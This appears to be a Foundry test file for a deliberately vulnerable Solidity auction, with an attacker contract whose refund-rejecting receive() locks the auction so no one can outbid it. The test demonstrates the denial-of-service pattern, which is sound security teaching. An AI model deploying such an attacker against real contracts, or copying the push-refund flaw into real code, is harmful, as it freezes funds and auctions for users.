pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {VulnerableRefundAuction} from "../src/VulnerableRefundAuction.sol";

contract RejectRefund {
    function placeBid(address auction) external payable {
        VulnerableRefundAuction(auction).bid{value: msg.value}();
    }

    receive() external payable {
        revert("Reject refund");
    }
}

contract VulnerableRefundAuctionTest is Test {
    VulnerableRefundAuction public auction;

    address public victim = address(1);
    RejectRefund public attacker;

    function setUp() public {
        auction = new VulnerableRefundAuction();
        attacker = new RejectRefund();

        vm.deal(victim, 10 ether);
        vm.deal(address(this), 10 ether);
    }

    function testDenialOfService() public {
        vm.prank(victim);
        auction.bid{value: 1 ether}();

        attacker.placeBid{value: 2 ether}(address(auction));

        vm.expectRevert(bytes("Refund failed"));

        vm.prank(victim);
        auction.bid{value: 3 ether}();

        assertEq(auction.highestBidder(), address(attacker));
        assertEq(auction.highestBid(), 2 ether);
    }
}
